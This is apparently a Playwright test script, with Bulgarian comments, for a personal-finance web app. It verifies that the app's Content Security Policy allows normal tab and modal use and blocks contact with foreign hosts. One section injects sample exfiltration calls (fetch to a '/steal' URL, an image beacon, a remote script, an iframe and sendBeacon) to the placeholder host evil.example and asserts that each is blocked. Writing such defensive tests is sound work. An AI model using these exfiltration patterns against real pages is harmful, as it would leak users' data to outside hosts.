# 2.32: CSP — страницата не може да говори с чужд хост; нормалната работа не нарушава политиката
import json, os
from playwright.sync_api import sync_playwright
B='http://localhost:%s/'%os.environ.get('TEST_PORT','18096')
STUB="window.Chart=function(){return{destroy(){},update(){}}};Chart.register=function(){};"
st={"version":16,"consent":{"v":"L4","at":"x"},"newsSeen":"2099","tourSeen":1,"privacyOnOpen":False,"budgets":{},"wallets":[{"id":"w1","name":"Банка","icon":"🏦","balance":8000,"group":"bank"}],"pockets":[]}
with sync_playwright() as pw:
    br=pw.chromium.launch(); ctx=br.new_context(viewport={'width':390,'height':844})
    p=ctx.new_page(); errs=[]; viol=[]; reqs=[]
    p.on('pageerror',lambda e: errs.append(str(e))); p.on('dialog',lambda d: d.accept())
    p.on('console',lambda m: viol.append(m.text) if 'Content Security Policy' in m.text or 'Content-Security-Policy' in m.text else None)
    import _route; H=_route.handler(B,STUB); hit=[]
    p.route('**/*',lambda r:(hit.append(r.request.url) if 'evil.example' in r.request.url else None, H(r))[1])
    p.on('request',lambda r: reqs.append(r.url)); fails={}
    p.on('requestfailed',lambda r: fails.__setitem__(r.url, r.failure))
    p.goto(B); p.wait_for_timeout(300)
    p.evaluate("st=>{localStorage.setItem('finance_lang','bg'); localStorage.setItem('finance_dashboard_v16', JSON.stringify(st))}", st)
    for _i in range(3):   # на CI понякога „load“ не идва навреме — чакаме само DOM и пробваме пак
        try: p.reload(wait_until='domcontentloaded', timeout=45000); break
        except Exception:
            if _i == 2: raise
    p.wait_for_timeout(1500); p.evaluate("closeModal()")
    base=len(viol)
    # нормална работа: обхождаме разделите и основните прозорци
    for t in ['home','money','analysis','portfolio','journal']:
        try: p.evaluate("t=>appShowTab(t)",t); p.wait_for_timeout(250)
        except Exception as e: pass
    for f in ['openA11y()','openCards()']:
        try: p.evaluate(f); p.wait_for_timeout(200); p.evaluate("closeModal()")
        except Exception as e: errs.append(f+': '+str(e)[:80])
    normal=viol[base:]
    # опити за кражба: всичко трябва да е блокирано
    base=len(viol)
    p.evaluate("""()=>{
      fetch('https://evil.example/steal?x=1').catch(()=>{});
      const i=new Image(); i.src='https://evil.example/p.gif'; document.body.appendChild(i);
      const s=document.createElement('script'); s.src='https://evil.example/x.js'; document.head.appendChild(s);
      const f=document.createElement('iframe'); f.src='https://evil.example/'; document.body.appendChild(f);
      navigator.sendBeacon && navigator.sendBeacon('https://evil.example/b','x');
    }""")
    p.wait_for_timeout(800)
    attack=viol[base:]
    leaked=list(hit)   # заявки, стигнали до мрежовия слой (CSP трябва да ги спре преди това)
R={'нарушения при нормална работа':len(normal),'блокирани опити':len(attack),'изтекли заявки към чужд хост':len(leaked),'грешки в страницата':len(errs)}
print(json.dumps(R,ensure_ascii=False))
assert not normal, normal[:3]
assert len(attack)>=4, attack
assert not leaked, leaked
assert not errs, errs[:3]
print('OK')
